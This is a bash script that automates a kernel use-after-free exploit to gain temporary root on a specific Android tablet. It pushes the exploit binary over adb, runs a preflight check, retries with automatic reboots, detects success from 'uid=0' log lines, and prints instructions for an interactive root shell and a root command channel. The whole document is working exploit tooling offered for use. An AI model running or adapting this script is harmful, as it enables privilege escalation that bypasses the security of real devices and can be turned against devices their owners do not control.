#!/usr/bin/env bash
# iQOO Pad 2 (iPA2453 / DPD2345, 6.1.172-android14-11-maybe-dirty)
# CVE-2026-98260 posix-cpu-timer UAF -> temporary root.
#
# One command does everything: preflight, push, run, collect logs, retry
# and, when the kernel forces it, reboot and try again.
#
#   ./run_root.sh              # auto mode
#   ./run_root.sh fullshell    # root shell only (no KernelSU needed)
#   ./run_root.sh fake         # root + KernelSU late-load
#
# Env: SERIAL=<adb serial>  ROUNDS=<max rounds>  WAIT=<seconds per round>

set -u

HERE="$(cd "$(dirname "$0")" && pwd)"
BIN="$HERE/timer_ipa2453"
PROBE="$HERE/probe.sh"
MODE="${1:-auto}"
ROUNDS="${ROUNDS:-3}"
WAIT="${WAIT:-420}"
SERIAL="${SERIAL:-}"

A() { if [ -n "$SERIAL" ]; then adb -s "$SERIAL" "$@"; else adb "$@"; fi; }
say()  { printf "\033[1;36m==>\033[0m %s\n" "$*"; }
warn() { printf "\033[1;33m[!]\033[0m %s\n" "$*"; }
die()  { printf "\033[1;31m[x]\033[0m %s\n" "$*" >&2; exit 1; }

[ -f "$BIN" ]  || die "missing binary: $BIN"
[ -f "$PROBE" ] || die "missing probe: $PROBE"
command -v adb >/dev/null 2>&1 || die "adb not found in PATH"

A wait-for-device >/dev/null 2>&1 || die "no device (check adb devices)"

MODEL=$(A shell getprop ro.product.model 2>/dev/null | tr -d "\r")
REL=$(A shell uname -r 2>/dev/null | tr -d "\r")
say "device : $MODEL"
say "kernel : $REL"
case "$REL" in
  6.1.172-android14-11*) : ;;
  *) warn "kernel is not 6.1.172-android14-11 - the profile may not match" ;;
esac

# ---- preflight ---------------------------------------------------------
A shell input keyevent KEYCODE_WAKEUP >/dev/null 2>&1 || true
A shell "echo 16384 > /sys/kernel/tracing/buffer_size_kb" >/dev/null 2>&1 \
  || warn "could not raise the tracefs ring (permissions?)"

if [ "$MODE" = auto ]; then
  if A shell "pm path me.weishu.kernelsu 2>/dev/null" 2>/dev/null | grep -q .; then
    MODE=fake
    say "mode   : fake (KernelSU manager found)"
  else
    MODE=fullshell
    say "mode   : fullshell (no KernelSU manager installed)"
  fi
else
  say "mode   : $MODE (forced)"
fi

# ---- push --------------------------------------------------------------
A push "$BIN" /data/local/tmp/timer_ipa2453 >/dev/null 2>&1 || die "push failed"
A push "$PROBE" /data/local/tmp/probe.sh >/dev/null 2>&1 || die "push failed"
A push "$HERE/collect.sh" /data/local/tmp/collect.sh >/dev/null 2>&1 || true
A shell "chmod 755 /data/local/tmp/timer_ipa2453 /data/local/tmp/probe.sh /data/local/tmp/collect.sh" >/dev/null 2>&1
LOG="/data/local/tmp/timer_${MODE}.log"

# ---- preflight (read only, must pass before anything risky) ----------
# The exploit is probabilistic: when a prerequisite is missing it does not
# fail cleanly, it parks a stale timer node in the kernel and the device has
# to be rebooted before the next try.  The self check answers the three
# questions that decide success, so a blocked device is caught here instead
# of after three reboots.
say "preflight (read only self check)"
PF=$(A shell "cd /data/local/tmp && ./timer_ipa2453 preflight 2>&1" 2>/dev/null | tr -d "\r")
if [ -n "$PF" ]; then
  echo "$PF" | sed "s/^/    /"
  FATAL=""
  for k in "timer alloc call site" "read trace_pipe_raw" "write tracing_on" "enable kmem events" "enlarge ring buffer" "cred layout shape"; do
    if echo "$PF" | grep -q "FAIL\] $k"; then
      FATAL="$FATAL $k"
    fi
  done
  if [ -n "$FATAL" ]; then
    warn "preflight found blocking problem(s):$FATAL"
    warn "the exploit would fail and leave the kernel holding a stale node - fix this first"
    warn "the full log is also on the device: /data/local/tmp/preflight.log"
    exit 3
  fi
  FAILS=$(echo "$PF" | grep "FAIL]" | sed "s/^ *//")
  if [ -n "$FAILS" ]; then
    warn "preflight reported failing check(s) that are not on the blocking list:"
    echo "$FAILS" | sed "s/^/    /"
  fi
  say "preflight ok - the profile matches this device"
else
  warn "preflight produced no output (checker did not run) - continuing anyway"
fi

# ---- run ---------------------------------------------------------------
run_once() {
  A shell "rm -f $LOG" >/dev/null 2>&1
  if [ "$MODE" = fullshell ]; then
    A shell "cd /data/local/tmp && nohup setsid ./timer_ipa2453 fullshell < probe.sh > $(basename $LOG) 2>&1 &" >/dev/null 2>&1
  else
    A shell "cd /data/local/tmp && nohup setsid ./timer_ipa2453 $MODE > $(basename $LOG) 2>&1 < /dev/null &" >/dev/null 2>&1
  fi
}

fetch_log() { A shell "cat $LOG 2>/dev/null" 2>/dev/null | tr -d "\r"; }

reboot_device() {
  say "rebooting the device (the kernel holds a stale timer node, reboot is the only safe cleanup)"
  A reboot >/dev/null 2>&1 || true
  sleep 25
  A wait-for-device >/dev/null 2>&1
  sleep 15
  A shell input keyevent KEYCODE_WAKEUP >/dev/null 2>&1 || true
  A shell "echo 16384 > /sys/kernel/tracing/buffer_size_kb" >/dev/null 2>&1 || true
}

r=1
while [ "$r" -le "$ROUNDS" ]; do
  say "round $r/$ROUNDS"
  run_once
  waited=0
  verdict=""
  while [ "$waited" -lt "$WAIT" ]; do
    sleep 5
    waited=$((waited + 5))
    LOGTXT=$(fetch_log)
    case "$LOGTXT" in
      *"child report uid=0 euid=0"*) verdict=ok; break ;;
      *"holding zombie"*|*"reboot required"*|*"holding child"*) verdict=park; break ;;
      *"child report missing"*) verdict=miss; break ;;
    esac
    case "$LOGTXT" in
      *"KSU_LOADED"*) verdict=ok; break ;;
    esac
  done
  LOGTXT=$(fetch_log)
  if [ -z "$LOGTXT" ]; then verdict=empty; fi

  case "$verdict" in
    ok)
      say "SUCCESS - credentials landed"
      echo "$LOGTXT" | grep -E "child report|ROOT PROOF|^id |context|selinux|^Uid|^Gid|^Cap|^Seccomp|KSU_|modules|root channel" | head -40
      echo
      say "full log: $LOG"
      cat <<EOF

Root shell on the device:
  adb shell
  cd /data/local/tmp
  ./timer_ipa2453 fullshell      # gives an interactive uid 0 shell

Root command channel (no reboot needed, survives until reboot):
  adb shell 
'
echo id > /data/local/tmp/rootsh/in; sleep 1; cat /data/local/tmp/rootsh/out
'


EOF
      exit 0
      ;;
    park)
      warn "the kernel holds a stale timer node - reboot required before the next try"
      echo "$LOGTXT" | tail -25
      ;;
    miss)
      warn "the child never reported back (vr.ko or the cred write did not land)"
      echo "$LOGTXT" | tail -25
      say "collecting the raw evidence from the device (read only, no reboot)"
      A shell "sh /data/local/tmp/collect.sh" >/dev/null 2>&1 || true
      A pull /data/local/tmp/collect.txt ./collect.txt >/dev/null 2>&1 || true
      if [ -f ./collect.txt ]; then
        say "evidence saved to ./collect.txt - the decisive lines:"
        grep -E 'child_report|child_status|\[child|Uid:|Gid:|Cap|selinux|getenforce|BTF|readable|woke|write_report' ./collect.txt 2>/dev/null | head -60 | sed "s/^/    /"
      else
        warn "could not pull the evidence file"
      fi
      ;;
    *)
      warn "no verdict yet (timeout or empty log)"
      echo "$LOGTXT" | tail -25
      ;;
  esac
  if [ "$r" -lt "$ROUNDS" ]; then
    # The binary knows whether the kernel still holds a stale timer node.
    # Rebooting when it does not only costs the user a boot; it also hides
    # the state we need to look at.
    case "$LOGTXT" in
      *"all exploit plants were reclaimed"*)
        say "no stale node was left behind - skipping the reboot"
        ;;
      *)
        reboot_device
        ;;
    esac
  fi
  r=$((r + 1))
done

die "no root after $ROUNDS rounds - send the log at $LOG for analysis"
